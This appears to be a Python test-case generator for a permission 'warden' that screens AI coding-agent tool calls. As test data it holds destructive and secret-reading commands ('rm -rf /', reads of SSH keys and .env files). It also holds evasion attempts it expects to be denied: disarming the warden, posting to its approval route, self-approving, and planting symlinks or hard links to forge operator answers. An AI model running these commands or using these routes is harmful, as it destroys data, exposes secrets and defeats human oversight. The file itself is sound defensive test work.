            envelopes={"default": envelope(network="yes")},
            tags=["envelope"],
        )
    )
    add(
        mk(
            "envelope broken json",
            payload("Read", {"file_path": "/work/a"}),
            envelopes={"default": '{"generated_by": '},
            tags=["envelope"],
        )
    )
    add(
        mk(
            "envelope missing task",
            payload("Read", {"file_path": "/work/a"}),
            envelopes={"default": {"generated_by": "x", "permissions": {}}},
            tags=["envelope"],
        )
    )

    # A registered envelope with NaN or an infinity in any number is
    # invalid (models.non_finite_error): an unreadable envelope, never a
    # null limit. JSON has no such literal; Python's reader takes NaN,
    # Infinity, -Infinity, and a number too large for a float.
    def raw_env(**perms: Any) -> str:
        return json.dumps(envelope(**perms), indent=2)

    for name, text in [
        ("nan velocity", raw_env(velocity_limit=float("nan"))),
        ("infinity torque", raw_env(torque_limit=float("inf"))),
        ("minus infinity bound", raw_env(workspace_bounds=[[0, 0, 0], [1, float("-inf"), 1]])),
        ("1e999 joint limit", raw_env(joint_limits={"j": [0, 1]}).replace("1\n", "1e999\n", 1)),
        ("nan string", raw_env(velocity_limit=" nan ")),
        (
            "nan in expr",
            raw_env(
                invariants=[
                    {
                        "type": "t",
                        "description": "d",
                        "enforce": False,
                        "expr": {"op": "equals", "path": "x", "value": [1, float("nan")]},
                    }
                ]
            ),
        ),
        ("two non-finite", raw_env(velocity_limit=float("inf"), torque_limit=float("nan"))),
    ]:
        for mode in ("enforce", "audit"):
            add(
                mk(
                    f"envelope {name} ({mode})",
                    payload("Read", {"file_path": "/work/a"}),
                    mode=mode,
                    envelopes={"default": text},
                    tags=["envelope", "non_finite"],
                )
            )
    add(
        mk(
            "envelope nan velocity hermes",
            payload("Read", {"file_path": "/work/a"}),
            fmt="hermes",
            envelopes={"default": raw_env(velocity_limit=float("nan"))},
            tags=["envelope", "non_finite"],
        )
    )
    # The plan the warden builds for an MCP call is invalid the same way when
    # the call's arguments hold such a number: an internal error, a deny.
    for mode in ("enforce", "audit"):
        add(
            mk(
                f"mcp nan argument ({mode})",
                payload("mcp__github__get_issue", {"n": float("nan"), "ok": 1.5}),
                mode=mode,
                tags=["mcp", "non_finite"],
            )
        )
    add(
        mk(
            "mcp nested infinities",
            payload("mcp__github__get_issue", {"a": {"b": [1, float("-inf")]}, "c": float("inf")}),
            tags=["mcp", "non_finite"],
        )
    )
    add(
        mk(
            "mcp 1e999 argument",
            payload("mcp__github__get_issue", {"n": 7}).replace(": 7", ": 1e999"),
            tags=["mcp", "non_finite"],
        )
    )
    add(
        mk(
            "mcp nan argument hermes",
            payload("mcp__github__get_issue", {"n": float("nan")}),
            fmt="hermes",
            tags=["mcp", "non_finite"],
        )
    )
    add(
        mk(
            "mcp nan argument not allowed",
            payload("mcp__slack__post", {"n": float("nan")}),
            tags=["mcp", "non_finite"],
        )
    )
    add(
        mk(
            "envelope nan session file",
            payload("Read", {"file_path": "/work/a"}),
            envelopes={"default": envelope(), "s1": raw_env(velocity_limit=float("nan"))},
            tags=["envelope", "non_finite"],
        )
    )
    add(
        mk(
            "envelope glob allowlist",
            bash(".venv/bin/pytest -q"),
            envelopes={"default": envelope(shell_allowlist=[".venv/bin/*"])},
            tags=["envelope", "shell"],
        )
    )
    add(
        mk(
            "envelope physical stakes",
            payload("Read", {"file_path": "/work/a"}),
            envelopes={"default": envelope(stakes="physical")},
            tags=["envelope"],
        )
    )

    # -- warden root state -----------------------------------------------------
    add(mk("disarmed enforce", bash("rm -rf /"), disarmed=True, tags=["disarm"]))
    add(mk("disarmed hermes", bash("rm -rf /"), disarmed=True, fmt="hermes", tags=["disarm"]))
    add(
        mk(
            "config names python",
            bash("ls"),
            config="verifier_client: python\nwarden_mode: enforce\n",
            tags=["config"],
        )
    )
    add(mk("config names go", bash("ls"), config="verifier_client: go\n", tags=["config"]))
    add(
        mk(
            "no mode uses config",
            bash("rm -rf /"),
            mode=None,
            config="warden_mode: enforce\n",
            tags=["config"],
        )
    )
    add(mk("no mode no config", bash("rm -rf /"), mode=None, tags=["config"]))
    tree_seed = (
        json.dumps(
            {
                "type": "session",
                "id": "s1",
                "ts": 1.0,
                "v": 1,
                "harness": "claude-code",
                "cwd": "/work",
            }
        )
        + "\n"
        + json.dumps({"type": "tool_call", "id": "aaaa0001", "parentId": None, "ts": 2.0})
        + "\n"
        + json.dumps({"type": "verdict", "id": "aaaa0002", "parentId": "aaaa0001", "ts": 3.0})
        + "\n"
        + json.dumps({"type": "state", "id": "aaaa0003", "parentId": "aaaa0002", "ts": 4.0})
        + "\n"
        + '{"type": "verdict", "id": "torn\n'
    )
    add(
        mk(
            "existing session tree",
            payload("Read", {"file_path": "/work/a"}),
            sessions={"s1": tree_seed},
            tags=["tree"],
        )
    )
    head_seed = (
        json.dumps({"type": "session", "id": "s1", "ts": 1.0})
        + "\n"
        + json.dumps({"type": "prompt", "id": "bbbb0001", "parentId": None, "ts": 2.0})
        + "\n"
        + json.dumps({"type": "head", "leafId": "bbbb0000", "ts": 3.0})
        + "\n"
        + json.dumps({"type": "label", "id": "bbbb0002", "parentId": "bbbb0001", "ts": 4.0})
        + "\n"
    )
    add(
        mk(
            "session tree head entry",
            payload("Read", {"file_path": "/work/a"}),
            sessions={"s1": head_seed},
            tags=["tree"],
        )
    )
    add(
        mk(
            "captures mirror allow",
            payload("Read", {"file_path": "/work/a"}, tool_use_id="t9"),
            captures=True,
            tags=["captures"],
        )
    )
    add(
        mk(
            "captures skip deny",
            payload("Read", {"file_path": "/etc/a"}),
            captures=True,
            tags=["captures"],
        )
    )
    add(
        mk(
            "captures pi tool",
            payload("read", {"path": "/work/a"}),
            fmt="pi",
            captures=True,
            tags=["captures"],
        )
    )
    add(
        mk(
            "coppice report allow",
            payload("Read", {"file_path": "/work/a"}),
            coppice=True,
            tags=["coppice"],
        )
    )
    add(mk("coppice report deny", bash("rm -rf /"), coppice=True, tags=["coppice"]))
    add(
        mk(
            "coppice report unicode clause",
            payload("TodoWrite", {}),
            coppice=True,
            tags=["coppice"],
        )
    )
    add(
        mk(
            "coppice tmux pane",
            payload("Read", {"file_path": "/work/a"}),
            coppice=True,
            env={"TMUX_PANE": "%3"},
            tags=["coppice"],
        )
    )
    add(
        mk(
            "herdr pane",
            payload("Read", {"file_path": "/work/a"}),
            env={"HERDR_PANE_ID": "h1"},
            tags=["coppice"],
        )
    )
    add(mk("ask flag", bash("rm -rf /"), extra_args=["--ask", "--ask-timeout", "1"], tags=["ask"]))
    # An operator answers the ask. An edit is a new call and passes the
    # whole warden again; a deny there stands, with no second ask.
    ask_args = ["--ask", "--ask-timeout", "10"]
    for name, answer in (
        ("operator allows", {"decision": "allow", "reason": "ok", "updatedInput": None}),
        ("operator denies", {"decision": "deny", "reason": "no", "updatedInput": None}),
        (
            "operator edit inside",
            {"decision": "allow", "reason": "ok", "updatedInput": {"command": "ls"}},
        ),
        (
            "operator edit outside",
            {"decision": "allow", "reason": "ok", "updatedInput": {"command": "rm -rf /tmp/x"}},
        ),
        (
            "operator edit into floor",
            {
                "decision": "allow",
                "reason": "ok",
                "updatedInput": {"command": "rm -rf ~/.config/coppice/coppice.toml"},
            },
        ),
        (
            "operator edit rank record",
            {
                "decision": "allow",
                "reason": "ok",
                "updatedInput": {"command": "daisugi rank record --judge owner"},
            },
        ),
        (
            "operator edit warden disarm",
            {
                "decision": "allow",
                "reason": "ok",
                "updatedInput": {"command": "daisugi warden disarm"},
            },
        ),
        (
            "operator edit npm start",
            {
                "decision": "allow",
                "reason": "ok",
                "updatedInput": {"command": "ls && npm start"},
            },
        ),
        (
            "operator edit not an object",
            {"decision": "allow", "reason": "ok", "updatedInput": "ls"},
        ),
        (
            "operator edit named",
            {
                "decision": "allow",
                "reason": "ok",
                "updatedInput": {"command": "rm /tmp/y"},
                "by": "ana",
                "whoFrom": "token",
            },
        ),
    ):
        add(
            mk(
                name,
                bash("rm -rf /work/x", tool_use_id="tu-1"),
                extra_args=ask_args,
                operator={"tool_use_id": "tu-1", "answer": answer},
                tags=["ask"],
            )
        )
    add(
        mk(
            "checkpoints flag",
            payload("Read", {"file_path": "/work/a"}),
            extra_args=["--checkpoints"],
            tags=["ask"],
        )
    )
    add(
        mk(
            "abbreviated flag",
            payload("Read", {"file_path": "/work/a"}),
            mode=None,
            extra_args=["--mo", "enforce"],
            tags=["argv"],
        )
    )
    add(
        mk(
            "flag equals form",
            payload("Read", {"file_path": "/work/a"}),
            mode=None,
            extra_args=["--mode=enforce"],
            tags=["argv"],
        )
    )
    # A bad flag denies on stdout for a format whose host never reads the
    # exit code (hermes, openclaw), not just via the empty-stdout exit-2
    # body that format never sees; claude keeps that plain exit-2 deny.
    for fmt in ("hermes", "openclaw", "claude"):
        add(
            mk(
                f"format {fmt} bad flag",
                payload("Read", {"file_path": "/work/a"}),
                fmt=fmt,
                extra_args=["--no-such-flag"],
                tags=["argv", "format"],
            )
        )
    dialect_cases(add)
    dialect_followup_cases(add)
    dialect_audit_cases(add)
    shell_access_cases(add)
    opaque_cases(add)
    daisugi_config_cases(add)
    graft_cases(add)
    warden_state_cases(add)
    data_home_cases(add)
    agent_mode_cases(add)
    state_link_cases(add)
    ask_link_cases(add)
    checkpoint_state_cases(add)
    line_reader_cases(add)
    standing_rule_cases(add)
    first_cd_cases(add)
    floor_cd_hint_cases(add)
    search_cd_hint_cases(add)
    host_ask_cases(add)
    ask_order_cases(add)
    invariant_cases(add)
    policy_cases(add)
    read_verb_cases(add)
    readback_grep_cases(add)
    class_a_env_cases(add)
    env_awk_gap_cases(add)
    handed_line_cases(add)
    narrow_cases(add)
    return C


def readback_grep_cases(add: Any) -> None:
    """Two changes for readback and grep patterns. The state rule asks whether
    a line names a data dir of the whole line, data included, and places the
    writes from the line with its data cut out (security O45): text a line
    writes can come back on the same line as a path it writes to. And a grep
    pattern is data when grep's output reaches only the terminal, so a grep
    for the answer route is no allow. Audit mode, so a deny is a standing
    rule's."""
    g = "{ROOT}/data/warden"
    route = "/api/ask/" + "answer"
    lines = {
        "readback echo then xargs": f'echo "{g}" > f && xargs -a f -I{{}} cp a {{}}/b',
        "readback echo then a substitution": f'echo "{g}" > f; cp a "$(cat f)/b"',
        "readback printf then xargs": f'printf "%s" "{g}" > f && xargs -a f -I{{}} touch {{}}/b',
        "readback heredoc then xargs": f"cat > f <<EOF\n{g}\nEOF\nxargs -a f -I{{}} cp a {{}}/b",
        "readback sed then xargs": f"sed -i 's|x|{g}|' f && xargs -a f -I{{}} cp a {{}}/b",
        "readback a note then a program": f"cat > n.md <<'EOF'\n{g}\nEOF\ngo test ./...",
        "readback a note": f'echo "the warden keeps its state in {g}" > notes.md',
        "readback a heredoc note": f"cat > notes.md <<'EOF'\nstate: {g}\nEOF",
        "readback a grep for the dir": f"grep -rn '{g}' src | head",
        "grep pattern the refused line": (
            "cd {ROOT}/repo && grep -rn "
            '"tap on the phone\\|can allow this one call" --include=*.go --include=*.py '
            "clients/go/internal src/opendaisugi | grep -v _test | head -5; "
            f'grep -rln "{route}" --include=*.go harness/coppice/internal | grep -v _test | head; '
            'grep -rn "\\"approve\\"" --include=*.go clients/go/internal/cli | grep -v _test | head -5'
        ),
        "grep pattern stderr dropped": f"grep -rn '{route}' src 2>/dev/null | tail -3",
        "grep pattern a post to the route": f"curl -X POST https://phone:8443{route}",
        "grep pattern then a post": f"grep -rl x src && curl -d '{{}}' http://127.0.0.1:8080{route}",
        "grep pattern a pattern file": f"grep -f {route} src",
        "grep pattern into xargs": f"grep -rho '{route}' src | head -1 | xargs curl",
        "grep pattern into a file": f"grep -rn '{route}' src > out.txt",
        "grep pattern in a substitution": f'grep "$(curl -s http://h{route})" f',
        "grep pattern a quoted option": f"grep '-f' '{route}' src",
    }
    files = {"repo": {"dir": True}, "data/warden": {"dir": True}}
    for name, cmd in lines.items():
        add(mk(name, bash(cmd), mode="audit", tags=["readback-grep"], files=files))


def search_cd_hint_cases(add: Any) -> None:
    """The search refusal names the fix when a cd to a plain name caused
    it: the line passes when each such cd is read as ``cd ./name``, which
    bash never looks up in CDPATH (board ruling A, 14 Nov;
    cmd-91d25d8d43a7fb6b). Any other search refusal is unchanged. Audit
    mode, so a deny is a standing rule's."""
    repo = "{ROOT}/repo"
    files = {"repo/series/organizing-people/book/chapters": {"dir": True}, "repo/go": {"dir": True}}
    grep = "grep -rli 'seam' book/chapters book/leadership data/read-next.json; ls sources/boxes"
    lines = {
        "search hint the refused book line": (
            f"cd {repo}; rm -f .box-strip.py; cd series/organizing-people; {grep}"
        ),
        "search hint the fix passes": (
            f"cd {repo}; rm -f .box-strip.py; cd ./series/organizing-people; {grep}"
        ),
        "search hint two plain cds": (
            "cd series && cd organizing-people && grep -r x book; cd series && ls"
        ),
        "search hint not when it reaches anyway": "cd go && grep -r x ~",
        "search hint not for a variable": 'cd "$D" && grep -r x .',
        "search hint not for a substitution": 'cd "$(git rev-parse --show-toplevel)" && grep -r x .',
    }
    for name, cmd in lines.items():
        add(mk(name, bash(cmd, cwd=repo), mode="audit", tags=["search-hint"], files=files))


def floor_cd_hint_cases(add: Any) -> None:
    """The floor refusal names the fix when a cd to a plain name caused it:
    the line passes when each such cd is read as ``cd ./name``, which bash
    never looks up in CDPATH (board ruling A, 14 Nov). Any other floor
    refusal is unchanged. Audit mode, so a deny is a standing rule's."""
    repo = "{ROOT}/repo"
    files = {"repo/clients/go/pando": {"dir": True}}
    lines = {
        "floor hint the refused test run": (
            "(cd clients/go && go test ./pando ./internal/hermesdb -count=1)"
        ),
        "floor hint two plain cds": "cd clients && cd go && go vet ./pando; cd clients && ls",
        "floor hint the fix passes": "(cd ./clients/go && go test ./pando ./internal/hermesdb)",
        "floor hint not when the floor is named": "cd go && cat ~/.config/coppice/coppice.toml",
        "floor hint not for a variable": 'cd "$D" && rm pando/a',
        "floor hint not for a substitution": 'cd "$(git rev-parse --show-toplevel)" && rm pando/a',
    }
    for name, cmd in lines.items():
        add(mk(name, bash(cmd, cwd=repo), mode="audit", tags=["floor-hint"], files=files))


def first_cd_cases(add: Any) -> None:
    """A line that starts with ``cd /abs`` into a folder that exists and may
    be entered is in that folder after it: the cwd it left is gone, so a
    search after a newline or ; is placed from the folder only (14 Nov,
    cmd-ef70b4a66360a045). The call starts two levels under the fake home,
    so a search placed from there after two cds up reaches the data dir.
    Every other cd keeps O28. Audit mode, so a deny is a standing rule's."""
    cli = "{ROOT}/repo/clients/go/internal/cli"
    files = {
        "repo/clients/go/internal/cli": {"dir": True},
        "shut": {"dir": True},
        "link": {"symlink": cli},
    }
    grep = "cd .. && cd .. && grep -rn 'install\\.Target(' --include=*.go . | grep -v '^./pando'"
    edit = "python3 - <<'EOF'\np = 'recipecmd.go'\nprint(p)\nEOF"
    start = FAKE_HOME + "/a/b"
    lines = {
        "first cd the refused line": f"cd {cli} && {edit}\n{grep}",
        "first cd a search after a semicolon": (
            f"cd {cli} && grep -n 'func run' *.go | head; "
            "grep -rn 'CommandID(' --include=*.go ../.. | head"
        ),
        "first cd a search after a heredoc": f"cd {cli} && {edit}\ngrep -rn 'Refusal' .. ../../",
        "first cd no cd": grep,
        "first cd a folder that does not exist": f"cd {{ROOT}}/repo/nope\n{grep}",
        "first cd after another command": f"rm -rf {cli}; cd {cli}\n{grep}",
        "first cd in a subshell": f"(cd {cli})\n{grep}",
        "first cd in a case": f"case a in b) cd {cli};; esac\n{grep}",
        "first cd in an if": f"if false; then cd {cli}; fi\n{grep}",
        "first cd through a symlink": f"cd {{ROOT}}/link\n{grep}",
        "first cd with an option": f"cd -P {cli}\n{grep}",
        "first cd by a variable": f'cd "$D"\n{grep}',
        "first cd redefined": f"cd() {{ :; }}; cd {cli}\n{grep}",
        "first cd and a pipe": f"cd {cli} | cat\n{grep}",
        "first cd in the background": f"cd {cli} & {grep}",
        "first cd then or": f"cd {cli} || {grep}",
        "first cd a folder that may not be entered": f"cd {{ROOT}}/shut\n{grep}",
    }
    for name, cmd in lines.items():
        add(
            mk(
                name,
                bash(cmd, cwd=start),
                mode="audit",
                tags=["first-cd"],
                files=files,
                modes={"shut": 0o600} if "entered" in name else None,
            )
        )


def standing_rule_cases(add: Any) -> None:
    """The standing rules judge what a call touches. Data a line
    writes (a cat or tee heredoc body, echo and printf words) is cut before
    the rules read it; a pando help or dry run passes; a search root after a
    substitution is placed by its literal tail; a relative word lands in a
    guarded dir from an unknown cwd only when its first parts are the dir's
    last parts; the chat verbs refuse only on a line that can send them; a
    secret file and the warden's own folder are refused; and a standing
    refusal names the proposal the owner can approve. Audit mode, so a deny
    is a standing rule's."""
    allowed = {
        "0237 grep in a pub-cache plugin": "grep -rn onnx ~/.pub-cache/hosted/pub.dev/onnx-1.4.0/",
        "0237 go env and the module cache": (
            'grep -rn "lead-x" ~/.config/go/env "$(go env GOMODCACHE)/go.example.com"'
        ),
        "0237 a module's cgo flags": (
            'grep -rn "pkg-config\\|#cgo LDFLAGS" '
            "\"$(go list -m -f '{{.Dir}}' go.example.com/lib)\"/*.go"
        ),
        "0237 cp into a pando package after a cd it cannot follow": (
            'cd "$(git rev-parse --show-toplevel)" && cp /tmp/x/a.go clients/go/pando/'
        ),
        "0237 heredoc report naming the floor config": (
            "cat > /work/r.md <<'EOF'\nedit ~/.config/coppice/coppice.toml\nEOF"
        ),
        "0237 echo naming the floor config": 'echo "edit ~/.config/coppice/coppice.toml" > note.md',
        "0237 heredoc report naming the store": (
            "cat > /work/x.md <<'EOF'\nrun daisugi pando import a.jsonl\n"
            "then look in ~/.opendaisugi/pando/work/main/*.jsonl\nEOF"
        ),
        "0237 tee heredoc to two files": "tee a.md b.md <<'E' >/dev/null\n~/.config/coppice\nE",
        "0237 pando help": "daisugi pando --help",
        "0237 pando import help": "daisugi pando import --help",
        "0237 pando import dry run": "daisugi pando import --from claude --dry-run",
        "0237 pando tend dry run": "daisugi pando tend --dry-run",
        "0237 a script that edits a test file": (
            "python3 - <<'EOF'\nfrom pathlib import Path\n"
            "p = Path('harness/coppice/internal/server/messages_test.go')\n"
            's = p.read_text().replace(\'{"cmd":"floor.chat"}\', \'{"cmd": "floor.chat"}\')\n'
            "p.write_text(s)\nEOF"
        ),
        "0237 a .env.example": "cat .env.example",
    }
    for name, cmd in allowed.items():
        add(mk(name, bash(cmd, cwd="/work"), mode="audit", tags=["standing-rules"]))
    refused = {
        "0237 the warden's own folder": "ls ~/.opendaisugi/warden",
        "0237 a pando write": "daisugi pando append x",
        "0237 a dry run that proposes": "daisugi pando import --dry-run --propose p.jsonl",
        "0237 a dry run word as a value": "daisugi pando import --branch --dry-run",
        "0237 a help word as a value": "daisugi pando append --store --help x",
        "0237 a redirect into the store": "echo x > ~/.opendaisugi/pando/work/main/a.jsonl",
        "0237 a .env file": "cat .env",
        "0237 an ssh key": "cat ~/.ssh/id_ed25519",
        "0237 a key file option": "tool --key-file=server.key",
        "0237 a heredoc piped to a shell": (
            "cat <<'EOF' | sh\nsed -i s/a/b/ ~/.config/coppice/coppice.toml\nEOF"
        ),
        "0237 a heredoc into the floor's config": (
            "cat > ~/.config/coppice/coppice.toml <<'EOF'\nx = 1\nEOF"
        ),
        "0237 a function that pipes a heredoc": (
            "f(){ cat <<EOF\nsed -i s/a/b/ ~/.config/coppice/coppice.toml\nEOF\n}; f | sh"
        ),
        "0237 a heredoc with a substitution": "cat > /work/o <<EOF\n$(cat ~/.config/coppice/coppice.toml)\nEOF",
        "0237 printf -v keeps its words": "printf -v c 'cat ~/.config/coppice/coppice.toml'",
        "0237 a chat read from outside the pane": (
            'setsid python3 -c \'import socket; send({"cmd":"floor.chat"})\''
        ),
        "0237 the chat over a socket": 'printf \'{"cmd":"floor.chat"}\' | nc -U $COPPICE_SOCK',
        "0237 approve from a pane": "daisugi warden approve cmd-0123456789abcdef",
    }
    for name, cmd in refused.items():
        add(mk(name, bash(cmd, cwd="/work"), mode="audit", tags=["standing-rules"]))
    add(
        mk(
            "0237 a .env read tool",
            payload("Read", {"file_path": "/work/.env"}, cwd="/work"),
            mode="audit",
            tags=["standing-rules"],
        )
    )
    add(
        mk(
            "0237 a warden folder read tool",
            payload(
                "Read", {"file_path": "{ROOT}/data/warden/envelopes/default.json"}, cwd="/work"
            ),
            mode="audit",
            tags=["standing-rules"],
        )
    )


def state_link_cases(add: Any) -> None:
    """GR-R-1: the warden reads its own state (the root, DISARMED, envelopes/
    and each envelope file) through no link, and only from files this user
    owns that group and other cannot write. Each refusal is a case whose call
    the planted state would ALLOW: DISARMED that is refused reads as not
    disarmed, an envelope that is refused is none. Each ends in a deny, and
    has an allow twin (``state ... ok``) so the set fails when the check is
    taken out and when it is too strict."""
    read = payload("Read", {"file_path": "/work/a.txt"})
    wipe = bash("rm -rf /")
    env_text = json.dumps(envelope(), indent=2)
    tag = ["state_links"]
    # Twins: the same state, reached the plain way, is honored.
    add(mk("state ok disarmed", wipe, disarmed=True, tags=tag))
    add(mk("state ok envelope", read, tags=tag))
    # The path DOWN TO the root may follow a link (GR-R-2).
    add(mk("state ok root behind symlinked parent", read, links={"parent": True}, tags=tag))
    add(
        mk(
            "state ok disarmed behind symlinked parent",
            wipe,
            disarmed=True,
            links={"parent": True},
            tags=tag,
        )
    )
    # A link AT the root or below is refused.
    add(mk("state root symlink disarmed", wipe, disarmed=True, links={"root": True}, tags=tag))
    add(mk("state root symlink envelope", read, links={"root": True}, tags=tag))
    add(mk("state envelopes dir symlink", read, links={"envelopes": True}, tags=tag))
    add(
        mk(
            "state envelopes dir symlink disarmed ok",
            wipe,
            disarmed=True,
            links={"envelopes": True},
            tags=tag,
        )
    )
    add(
        mk(
            "state DISARMED symlink",
            wipe,
            files={
                "data/warden/DISARMED": {"symlink": "{ROOT}/real-disarmed"},
                "real-disarmed": {"text": "disarmed by operator\n"},
            },
            tags=tag,
        )
    )
    add(
        mk(
            "state DISARMED hard link",
            wipe,
            files={
                "data/warden/DISARMED": {"text": "disarmed by operator\n"},
                "zz-second-name": {"hardlink": "data/warden/DISARMED"},
            },
            tags=tag,
        )
    )
    add(
        mk(
            "state DISARMED directory",
            wipe,
            files={"data/warden/DISARMED": {"dir": True}},
            tags=tag,
        )
    )
    add(
        mk(
            "state DISARMED world writable",
            wipe,
            files={"data/warden/DISARMED": {"text": "disarmed by operator\n", "mode": 0o666}},
            tags=tag,
        )
    )
    add(
        mk(
            "state DISARMED group writable",
            wipe,
            files={"data/warden/DISARMED": {"text": "disarmed by operator\n", "mode": 0o620}},
            tags=tag,
        )
    )
    add(
        mk(
            "state envelope symlink",
            read,
            envelopes={},
            files={
                "data/warden/envelopes/default.json": {"symlink": "{ROOT}/real-envelope.json"},
                "real-envelope.json": {"text": env_text},
            },
            tags=tag,
        )
    )
    add(
        mk(
            "state envelope hard link",
            read,
            files={"zz-second-name": {"hardlink": "data/warden/envelopes/default.json"}},
            tags=tag,
        )
    )
    add(
        mk(
            "state envelope world writable",
            read,
            modes={"data/warden/envelopes/default.json": 0o646},
            tags=tag,
        )
    )
    add(
        mk(
            "state envelope group writable",
            read,
            modes={"data/warden/envelopes/default.json": 0o664},
            tags=tag,
        )
    )
    add(
        mk(
            "state envelopes dir world writable",
            read,
            modes={"data/warden/envelopes": 0o757},
            tags=tag,
        )
    )
    add(mk("state root world writable", read, modes={"data/warden": 0o757}, tags=tag))
    add(
        mk(
            "state root group writable disarmed",
            wipe,
            disarmed=True,
            modes={"data/warden": 0o770},
            tags=tag,
        )
    )
    # A session's own envelope is read the same way.
    add(
        mk(
            "state session envelope world writable",
            payload("Read", {"file_path": "/work/a.txt"}, sid="s1"),
            pin="s1",
            envelopes={"s1": envelope()},
            modes={"data/warden/envelopes/s1.json": 0o666},
            tags=tag,
        )
    )


def checkpoint_state_cases(add: Any) -> None:
    """GR-R-1, GR-R-9: the checkpoint state (``checkpoint-state/<sid>.json``,
    the prompt a checkpoint was last taken for) is read through no link and
    only from a file this user owns that group and other cannot write; a
    refused state reads as none, so the checkpoint is taken. The warden's own
    write of it replaces a link at the file and never writes through it. The
    set holds ``ok`` (a plain state for this prompt: no checkpoint, nothing
    rewritten) and ``absent`` (the checkpoint is taken and the state made) as
    its twins."""
    work = "{ROOT}/work"
    row = {
        "type": "user",
        "uuid": "u1",
        "parentUuid": None,
        "sessionId": "s1",
        "timestamp": "2026-08-27T10:00:00Z",
        "message": {"role": "user", "content": "hi"},
    }
    call = payload(
        "Read",
        {"file_path": f"{work}/a.txt"},
        cwd=work,
        transcript_path=f"{work}/t.jsonl",
    )
    env_ = {"default": envelope(file_read=[f"{work}/**"])}
    state = "data/warden/checkpoint-state/s1.json"
    same = json.dumps({"prompt": "u1"})
    base = {"work/t.jsonl": {"text": json.dumps(row) + "\n"}}
    tag = ["checkpoint_state"]

    def c(name: str, files: dict[str, Any] | None = None, **kw: Any) -> None:
        add(
            mk(
                name,
                call,
                envelopes=env_,
                files={**base, **(files or {})},
                repos=["work"],
                extra_args=["--checkpoints"],
                tags=tag,
                **kw,
            )
        )

    c("checkpoint state absent")
    c("checkpoint state ok", {state: {"text": same}})
    c(
        "checkpoint state symlink",
        {state: {"symlink": "{ROOT}/real-state.json"}, "real-state.json": {"text": same}},
    )
    c("checkpoint state group writable", {state: {"text": same, "mode": 0o664}})
    c("checkpoint state hard link", {state: {"text": same}, "zz-second-name": {"hardlink": state}})
    c("checkpoint state dir symlink", {state: {"text": same}}, links={"checkpoint-state": True})


def ask_link_cases(add: Any) -> None:
    """GR-R-10: the ask channel is read and written through no link.
    ``operator.json``, ``asks/`` and ``answers/`` behind a link used to let a
    concurrent workspace write supply an allow: the fake operator answers
    through the link and the old warden honors it. Each case ends in a deny with
    the channel refused, and ``ask operator allows`` (the case of the same
    call with the plain channel) is its twin, so the set fails when the check
    is taken out and when it is too strict. The ask timeout is short for the
    cases that would wait it out."""
    ask_args = ["--ask", "--ask-timeout", "2"]
    answer = {"decision": "allow", "reason": "ok", "updatedInput": None}
    call = bash("rm -rf /work/x", tool_use_id="tu-1")
    op = {"tool_use_id": "tu-1", "answer": answer}
    tag = ["ask", "state_links"]
    add(mk("ask channel ok", call, extra_args=ask_args, operator=op, tags=tag))
    for name, links in (
        ("ask answers dir symlink", {"answers": True}),
        ("ask asks dir symlink", {"asks": True}),
        ("ask operator.json symlink", {"operator": True}),
    ):
        add(mk(name, call, extra_args=ask_args, operator=op, links=links, tags=tag))
    add(
        mk(
            "ask operator.json group writable",
            call,
            extra_args=ask_args,
            operator=op,
            modes={"data/warden/operator.json": 0o664},
            tags=tag,
        )
    )
    add(
        mk(
            "ask operator.json hard link",
            call,
            extra_args=ask_args,
            operator=op,
            files={"zz-second-name": {"hardlink": "data/warden/operator.json"}},
            tags=tag,
        )
    )
    # What stands at the answer file's own name: the operator writes in place
    # (FakeOperator "plant"), so a link, a second name or a loose mode is what
    # the warden meets. Each answer is otherwise valid, so only the check denies.
    for name, plant in (
        ("ask answer file symlink", "symlink"),
        ("ask answer file hard link", "hardlink"),
        ("ask answer file group writable", "group_writable"),
    ):
        add(
            mk(
                name,
                call,
                extra_args=ask_args,
                operator={**op, "plant": plant},
                tags=tag,
            )
        )


def agent_mode_cases(add: Any) -> None:
    """F11: the per-agent mode marker, <warden root>/agents/<floor>/<pane>.mode.

    Only the bytes ``watching`` (one newline after it at most), in a
    regular file named for the calling pane (COPPICE_PANE, coppice's own
    id shape) in the calling floor's directory (the key of COPPICE_SOCK),
    lower an enforce hook to audit. Every other marker leaves the hook's
    mode (F11-R-1, F11-R-2, F11-R-6). Each case that ends in a deny has a
    twin, ``agent mode watching``, where the same call is lowered, so the
    set fails when the marker code is taken out.
    """
    me = {"COPPICE_PANE": "w1:p1", "COPPICE_SOCK": "/run/coppice/floor-a.sock"}
    mark = "data/warden/agents/{FLOOR}/w1:p1.mode"
    outside = payload("Read", {"file_path": "/etc/passwd"})
    for name, files, env in (
        ("missing", None, me),
        ("garbage", {mark: {"text": "banana\n"}}, me),
        ("watching", {mark: {"text": "watching\n"}}, me),
        ("watching no newline", {mark: {"text": "watching"}}, me),
        ("watching two newlines", {mark: {"text": "watching\n\n"}}, me),
        ("watching crlf", {mark: {"text": "watching\r\n"}}, me),
        ("watching upper", {mark: {"text": "WATCHING\n"}}, me),
        ("enforcing", {mark: {"text": "enforcing\n"}}, me),
        ("off", {mark: {"text": "off\n"}}, me),
        ("empty", {mark: {"text": ""}}, me),
        ("too big", {mark: {"text": "watching\n" + " " * 60}}, me),
        ("bad utf8", {mark: {"hex": "ff77617463680a"}}, me),
        ("symlink", {"w.txt": {"text": "watching\n"}, mark: {"symlink": "{ROOT}/w.txt"}}, me),
        ("fifo", {mark: {"fifo": True}}, me),
        ("directory", {mark: {"dir": True}}, me),
        ("other pane", {"data/warden/agents/{FLOOR}/w1:p2.mode": {"text": "watching\n"}}, me),
        (
            "other floor",
            {
                "data/warden/agents/{FLOOR=/run/coppice/floor-b.sock}/w1:p1.mode": {
                    "text": "watching\n"
                }
            },
            me,
        ),
        (
            "other floor same pane both",
            {
                "data/warden/agents/{FLOOR=/run/coppice/floor-b.sock}/w1:p1.mode": {
                    "text": "watching\n"
                },
                mark: {"text": "enforcing\n"},
            },
            me,
        ),
        ("no floor dir", {"data/warden/agents/w1:p1.mode": {"text": "watching\n"}}, me),
        ("no sock", {mark: {"text": "watching\n"}}, {"COPPICE_PANE": "w1:p1"}),
        ("empty sock", {mark: {"text": "watching\n"}}, {**me, "COPPICE_SOCK": ""}),
        (
            "traversal",
            {"data/warden/agents/w1:p1.mode": {"text": "watching\n"}, mark: {"text": "watching\n"}},
            {**me, "COPPICE_PANE": "../w1:p1"},
        ),
        (
            "traversal inside",
            {mark: {"text": "watching\n"}},
            {**me, "COPPICE_PANE": "w1:p1/../w1:p1"},
        ),
        ("long id", {mark: {"text": "watching\n"}}, {**me, "COPPICE_PANE": "w1:p1234567890"}),
